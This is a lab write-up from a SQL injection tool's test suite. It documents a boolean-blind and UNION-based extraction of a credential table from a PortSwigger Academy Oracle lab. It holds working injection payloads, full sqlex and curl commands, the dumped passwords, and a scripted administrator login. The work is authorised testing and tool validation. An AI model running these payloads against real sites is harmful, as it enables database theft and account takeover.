# LAB-20 — PortSwigger Web Security Academy, Oracle credential table

**Target** `https://0a2800f804156c728232e36700ed008a.web-security-academy.net/filter?category=Pets`
**Lab objective** — "the results from the query are returned in the response, so you can
use a UNION attack to retrieve data from other tables: determine the name of the table
holding usernames and passwords and the columns it contains, retrieve its contents, then
log in as `administrator`". The instance handed out for this run is backed by **Oracle
11g XE**.
**Transcript** [`../transcripts/LAB-20-portswigger-oracle-union.txt`](../transcripts/LAB-20-portswigger-oracle-union.txt)
**Generated report** [`LAB-20-report.md`](LAB-20-report.md) — captured before the report
generator was fixed, and the instance was gone before it could be regenerated, so it still
shows the two defects that artifact exposed: a resumed run reporting its own resumption as
"observed evidence", and a "Reproduction with sqlex" line reconstructed from flags rather
than echoing the command actually run. Both are fixed in the tree; see
[`../transcripts/LAB-01-report.md`](../transcripts/LAB-01-report.md) for current output.
**Instance** ephemeral — Academy labs are torn down after a period of inactivity, so the
URL above no longer resolves. Everything below was captured while it was live.

Every other lab in this directory runs on localhost against a database whose contents
this repository controls. This one is a live, third-party, internet-hosted target with a
per-user randomised schema — nothing about it was known in advance, including the DBMS.
It is also the first target here that **echoes the injected value back into the page
body**, which broke inference outright the first time it was run (see
[FIXES #18](../FIXES.md)).

The lab statement asks for a UNION attack. `sqlex` has no UNION technique — `-t` offers
`B`, `E`, `T` and `O` — so the whole lab was solved **boolean-blind**, one bit per
request. UNION is used below only as an independent oracle to check the tool's answers.

## The injection point

`/filter?category=<value>` is concatenated into a `WHERE` clause. A quote breaks it:

```
$ curl -s -o /dev/null -w '%{http_code} %{size_download}\n' ".../filter?category=Pets'"
500 2495
```

and the true/false split is visible in the response body:

| request | bytes |
| --- | --- |
| `category=Pets` | 9001 |
| `category=Pets' AND 1=1--` | 9008 |
| `category=Pets' AND 1=2--` | 3970 |
| `category=Pets' OR 1=1--` | 28168 |

`sqlex` settled on the `OR` form, which is the awkward direction: with `OR`, the page
that resembles the *unmodified* page is the **false** one. Every previous lab used
`AND`, where it is the true one.

## The run

```sh
sqlex -u ".../filter?category=Pets" -b --flush-session --threads 8 \
      --banner --current-user --current-db

sqlex -u ".../filter?category=Pets" -b --threads 8 -D PETER --tables
sqlex -u ".../filter?category=Pets" -b --threads 8 -D PETER -T USERS_XRVGLY --columns --count
sqlex -u ".../filter?category=Pets" -b --threads 8 -D PETER \
      -T USERS_XRVGLY -C USERNAME_TPESVP,PASSWORD_TZWTGJ --dump
```

No `--dbms`, no `--technique`, no `--string`, no prefix/suffix hints. The backend was
unknown before the run, and the table name and both column names are randomised per lab
instance — `USERS_XRVGLY`, `USERNAME_TPESVP` and `PASSWORD_TZWTGJ` are what this instance
happened to generate, so nothing here could have been guessed from a wordlist.

## Result

```
[SUCCESS] 'category' is vulnerable
  Backend  : Oracle
  Technique: boolean-based blind
  Title    : OR boolean-based blind - WHERE or HAVING clause
  Payload  : ' OR 08197=8197-- wXyW

[INFO] banner: 'Oracle Database 11g Express Edition Release 11.2.0.2.0 - 64bit Production'
[INFO] current user: 'PETER'
[INFO] current database: 'PETER'

[INFO] database 'PETER' tables:
  [1] USERS_XRVGLY
  [2] PRODUCTS

[INFO] table 'PETER.USERS_XRVGLY' columns:
  [1] USERNAME_TPESVP
  [2] PASSWORD_TZWTGJ
  [3] EMAIL

[INFO] table 'PETER.USERS_XRVGLY' has 3 entries

[INFO] dumping table 'PETER.USERS_XRVGLY' (3 rows)

+-----------------+----------------------+
| USERNAME_TPESVP | PASSWORD_TZWTGJ      |
+-----------------+----------------------+
| administrator   | iwbhmukch2yrzunp6a0t |
| wiener          | y0zbtygdmzncpheveq75 |
| carlos          | cpfdgw1by6z0uzqsppwh |
+-----------------+----------------------+
```

## Ground truth

There is no database console for a hosted lab, so the check is a UNION attack driven by
hand — a different technique, reading the same rows through a different code path in the
application:

```sh
curl -s ".../filter?category=Pets'+UNION+SELECT+banner,NULL+FROM+v\$version--"
# CORE  11.2.0.2.0  Production        (one of the v$version rows; 11.2.0.2.0 agrees
#                                      with the banner sqlex read)

curl -s ".../filter?category=Pets'+UNION+SELECT+table_name,NULL+FROM+all_tables+WHERE+owner='PETER'--"
# PRODUCTS
# USERS_XRVGLY

curl -s ".../filter?category=Pets'+UNION+SELECT+column_name,NULL+FROM+all_tab_columns+WHERE+table_name='USERS_XRVGLY'--"
# EMAIL
# PASSWORD_TZWTGJ
# USERNAME_TPESVP

curl -s ".../filter?category=Pets'+UNION+SELECT+USERNAME_TPESVP,PASSWORD_TZWTGJ+FROM+USERS_XRVGLY--"
# administrator  iwbhmukch2yrzunp6a0t
# carlos         cpfdgw1by6z0uzqsppwh
# wiener         y0zbtygdmzncpheveq75
```

Both table names, all three column names and all three username/password pairs match
character for character, and the version agrees (`v$version` has several rows; `sqlex`
read the product banner, the UNION output above shows the `CORE` row). Row *order*
differs — the blind dump reads rows by `ROWNUM` while the UNION result is rendered in
whatever order the application prints it — and `EMAIL` was enumerated but deliberately
not dumped (`-C` named two columns).

## Solving the lab

The dumped `administrator` password logs in — plain `curl`, no browser, `$B` being the
lab origin:

```sh
CSRF=$(curl -s -c c.txt "$B/login" | grep -oP 'name="csrf" value="\K[^"]+')
curl -s -b c.txt -c c.txt -d "csrf=$CSRF&username=administrator&password=iwbhmukch2yrzunp6a0t" "$B/login"
curl -s -b c.txt "$B/my-account"
```

```
Your username is: administrator
Congratulations, you solved the lab
<div class='widgetcontainer-lab-status is-solved'>
```

The lab's own status widget flipped to **Solved** — the credential came out of the blind
dump, so the lab server itself is the last check on the extracted data.

## Cost

| Phase | Requests | Time |
| --- | --- | --- |
| Detection + banner + user + current DB (cold) | 735 | 193.7s |
| Tables in `PETER` | 178 | 95.4s |
| Columns + row count of `USERS_XRVGLY` | 307 | 105.6s |
| Dump 3 × 2 fields, plus `--report` | 650 | 147.3s |
| Same dump again, warm session | 5 | 4.0s |
| **Total** | **1,875** | **9m 06s** |

About 3.4 requests per second over the internet at `--threads 8` — latency-bound, not
tool-bound; the lab absorbed it without rate-limiting or blocking. The warm run is the
session cache doing its job: the same table, re-printed, without re-extracting a single
character.

## What this lab broke

Three defects, all found here and fixed in the tree:

- **[#18](../FIXES.md)** — inference answered *true* to every question. This is the first
  target that reflects the injected payload into the response, and the inference
  comparison asked "does this page differ from the base page", which reflection makes
  true unconditionally. Extraction now decides by nearest reference (true page vs false
  page) instead, which is also what makes the `OR`-direction vector above work.
- **[#19](../FIXES.md)** — `--count` was documented and implemented nowhere. It now
  prints the row count (`3 entries` above).

- **[#20](../FIXES.md)** — a run resumed from a session file reported its finding as
  `tentative` in the generated report, because the confidence was never restored
  alongside the payload. Only confirmed findings are ever written to a session, so a
  resumed one now says `confirmed`.

## Why this lab is worth having

It removes the two standing objections to the rest of the suite at once. The target was
not written by the author of the tool, and it was not running on the author's machine:
randomised schema, unknown backend, TLS, latency, and an application that reflects input.
The tool was pointed at it with no hints and produced the administrator's password.
